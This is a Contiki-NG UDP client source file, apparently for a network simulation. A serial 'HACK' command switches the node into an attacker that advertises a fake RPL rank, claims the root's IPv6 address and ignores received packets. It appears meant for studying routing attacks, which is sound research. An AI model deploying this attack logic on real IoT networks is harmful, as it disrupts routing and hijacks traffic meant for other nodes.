#include "contiki.h"
#include "net/routing/routing.h"
#include "random.h"
#include "net/netstack.h"
#include "net/ipv6/simple-udp.h"
#include "net/ipv6/uip-ds6.h"
#include "net/routing/rpl-lite/rpl.h"
#include "dev/serial-line.h" /* ADDED: To listen for injection commands via serial port */
#include <stdint.h>
#include <inttypes.h>
#include <string.h> 

#include "sys/log.h"
#define LOG_MODULE "App"
#define LOG_LEVEL LOG_LEVEL_INFO

#define WITH_SERVER_REPLY  1
#define UDP_CLIENT_PORT 8765
#define UDP_SERVER_PORT 5678
#define SEND_INTERVAL     (10 * CLOCK_SECOND)

static struct simple_udp_connection udp_conn;
static uint32_t rx_count = 0;
int8_t is_malicious = 0; /* Attack switch: 0 = Normal, 1 = Attacker */

/*---------------------------------------------------------------------------*/
PROCESS(udp_client_process, "UDP client");
AUTOSTART_PROCESSES(&udp_client_process);
/*---------------------------------------------------------------------------*/
static void
udp_rx_callback(struct simple_udp_connection *c,
         const uip_ipaddr_t *sender_addr,
         uint16_t sender_port,
         const uip_ipaddr_t *receiver_addr,
         uint16_t receiver_port,
         const uint8_t *data,
         uint16_t datalen)
{
  if(is_malicious == 1) {
      /* If malicious, drop the packet (Blackhole Effect) */
      LOG_INFO(">>> BLACKHOLE: Packet dropped! <<<\n");
  } else {
      /* If normal, act like a standard node */
      LOG_INFO("Received response '%.*s' from ", datalen, (char *) data);
      LOG_INFO_6ADDR(sender_addr);
      LOG_INFO_("\n");
  }
  rx_count++;
}
/*---------------------------------------------------------------------------*/
PROCESS_THREAD(udp_client_process, ev, data)
{
  static struct etimer periodic_timer;
  static char str[32];
  uip_ipaddr_t dest_ipaddr;
  static uint32_t tx_count;
  static uint32_t missed_tx_count;

  PROCESS_BEGIN();

  simple_udp_register(&udp_conn, UDP_CLIENT_PORT, NULL, UDP_SERVER_PORT, udp_rx_callback);
  etimer_set(&periodic_timer, random_rand() % SEND_INTERVAL);
  
  LOG_INFO("Node 2 started. Acting as a NORMAL node for now...\n");

  while(1) {
    /* Wait for any event (Timer or Serial Port) */
    PROCESS_WAIT_EVENT();

    /* --- CATCH THE SECRET COMMAND FROM JAVASCRIPT (SERIAL INJECTION) --- */
    if(ev == serial_line_event_message && data != NULL) {
        if(strncmp((char *)data, "HACK", 4) == 0) {
            is_malicious = 1; /* Turn into an attacker */
            LOG_INFO(">>> SERIAL INJECTION SUCCESS: NODE 2 IS NOW MALICIOUS! <<<\n");
        }
    }

    /* --- NORMAL TIMER LOOP --- */
    if(ev == PROCESS_EVENT_TIMER && data == &periodic_timer) {

        /* If malicious, manipulate the control plane (RPL Rank) */
        if(is_malicious == 1) {
            curr_instance.dag.rank = 128; /* Fake Rank */
            if(tx_count % 5 == 0) {
                LOG_INFO(">>> WARNING: Fake Rank broadcasting started... <<<\n");
            }
        }

        if(NETSTACK_ROUTING.node_is_reachable() && NETSTACK_ROUTING.get_root_ipaddr(&dest_ipaddr)) {
              
              /* IP Usurpation (Identity Theft) */
              if(is_malicious == 1) {
                 uip_ds6_addr_add(&dest_ipaddr, 0, ADDR_MANUAL);
              }

          if(tx_count % 10 == 0) {
            LOG_INFO("Tx/Rx/MissedTx: %" PRIu32 "/%" PRIu32 "/%" PRIu32 "\n", tx_count, rx_count, missed_tx_count);
          }
          LOG_INFO("Sending request %"PRIu32" to ", tx_count);
          LOG_INFO_6ADDR(&dest_ipaddr);
          LOG_INFO_("\n");
          snprintf(str, sizeof(str), "hello %" PRIu32 "", tx_count);
          simple_udp_sendto(&udp_conn, str, strlen(str), &dest_ipaddr);
          tx_count++;
        } else {
          LOG_INFO("Not reachable yet\n");
          if(tx_count > 0) { missed_tx_count++; }
        }

        etimer_set(&periodic_timer, SEND_INTERVAL - CLOCK_SECOND + (random_rand() % (2 * CLOCK_SECOND)));
    }
  }
  PROCESS_END();
}